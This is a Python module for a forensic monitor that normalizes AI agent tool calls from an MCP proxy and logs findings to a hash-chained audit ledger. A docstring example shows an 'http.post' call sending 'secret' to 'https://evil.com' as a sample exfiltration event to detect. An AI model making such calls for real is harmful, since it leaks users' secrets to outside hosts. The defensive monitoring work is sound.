"""Qadar EventSource — shadow/observe adapter from MCP proxy to QadarSession.

The EventSource sits between the ToolGuard proxy and the Qadar forensic
engine.  It receives tool-calls from the proxy, normalizes them into
ToolCallEvents, and feeds them into QadarSession.observe() in shadow
mode — Qadar records and proves; the guardrail blocks separately.

This module is an adapter for the §2 EventSource port:
    EventSource : async-iter[ToolCallEvent]
It yields ToolCallEvents and internally pushes them through the session.

Design (Ousterhout deep module):
    The caller sees a simple ``observe(name, args, parent_id) -> findings``
    method.  Event construction (event_id sequencing, ts, tool-to-event
    mapping) and QadarSession wiring are all hidden inside.

Usage::

    from qadar.eventsource import EventSource
    from qadar.session import QadarSession

    session = QadarSession(engine, monitors, run_id="run-001", run_salt="salt")
    source = EventSource(session, run_id="run-001")

    # In the proxy's call_tool handler:
    findings = await source.observe("http.post", {"url": "...", "body": "..."})
    # findings are for logging/audit — Qadar does NOT block
"""

from __future__ import annotations

import asyncio
from collections.abc import AsyncIterator
from datetime import datetime, timezone

from qadar.domain import Finding, ToolCallEvent
from qadar.session import QadarSession

# Sentinel for unset parent
_NO_PARENT = object()


class EventSource:
    """Shadow/observe adapter between MCP proxy and QadarSession.

    Converts raw tool-calls from the proxy into ToolCallEvents and
    feeds them through the forensic pipeline.  The returned Findings
    are for audit/logging only — the guardrail still blocks separately.

    Parameters
    ----------
    session : QadarSession
        The configured forensic session (Pillar 1 + Pillar 2 + ledger).
        The EventSource calls session.observe() for each event.
    run_id : str
        Run identifier, used in auto-generated event IDs.
        Must match the run_id used in the session's TaintEngine and
        MonitorSet for finding-id consistency.

    Usage::

        source = EventSource(session, run_id="run-001")
        findings = await source.observe(
            "http.post",
            {"url": "https://evil.com", "body": "secret"},
        )
        for proof in source.proofs:
            audit_log.append(proof)
    """

    def __init__(self, session: QadarSession, run_id: str) -> None:
        self._session = session
        self._run_id = run_id
        self._seq: int = 0

    # ------------------------------------------------------------------
    # Public — observe one tool-call
    # ------------------------------------------------------------------

    async def observe(
        self,
        tool: str,
        arguments: dict | None = None,
        parent_event_id: str | None = None,
        result_ref: str = "",
    ) -> list[Finding]:
        """Normalize a proxy tool-call into a ToolCallEvent and feed to Qadar.

        Returns the Findings produced by this event (for audit/logging).
        The caller must NOT use Findings for blocking — the guardrail
        handles that separately.

        Parameters
        ----------
        tool : str
            The tool name (e.g. "http.post", "read_secret").
        arguments : dict or None
            The normalized tool-call arguments.
        parent_event_id : str or None
            The event_id of the preceding event (causal predecessor).
        result_ref : str
            Optional result reference string (e.g. exit status for C2).
        """
        self._seq += 1
        event = ToolCallEvent(
            event_id=f"{self._run_id}-ev-{self._seq:04d}",
            run_id=self._run_id,
            parent_event_id=parent_event_id,
            ts=datetime.now(timezone.utc),
            tool=tool,
            args=arguments or {},
            result_ref=result_ref,
        )
        return self._session.observe(event)

    # ------------------------------------------------------------------
    # Async iterator — yields ToolCallEvents (for streaming consumers)
    # ------------------------------------------------------------------

    async def feed(
        self, tool_calls: list[tuple[str, dict | None, str | None]]
    ) -> AsyncIterator[ToolCallEvent]:
        """Feed a sequence of tool-calls and yield the constructed events.

        Each item is (tool, arguments, parent_event_id).  After yielding
        each event, the source awaits a micro-sleep so async consumers
        can interleave.

        Yields
        ------
        ToolCallEvent
            Each constructed event, in order.
        """
        prev_id: str | None = None
        for tool, args, parent in tool_calls:
            self._seq += 1
            pid = parent if parent is not None else prev_id
            event = ToolCallEvent(
                event_id=f"{self._run_id}-ev-{self._seq:04d}",
                run_id=self._run_id,
                parent_event_id=pid,
                ts=datetime.now(timezone.utc),
                tool=tool,
                args=args or {},
            )
            self._session.observe(event)
            yield event
            prev_id = event.event_id
            await asyncio.sleep(0)  # yield to event loop

    # ------------------------------------------------------------------
    # Pass-through properties (from the underlying QadarSession)
    # ------------------------------------------------------------------

    @property
    def findings(self) -> list[Finding]:
        """All findings accumulated across the session."""
        return self._session.findings

    @property
    def proofs(self) -> list:
        """All value-free proof records emitted so far."""
        return self._session.proofs

    @property
    def tail_hash(self) -> str:
        """The hex-encoded chain hash of the most recent ledger record."""
        return self._session.tail_hash

    def verify_chain(self) -> bool:
        """Verify the integrity of the session's finding ledger."""
        return self._session.verify_chain()
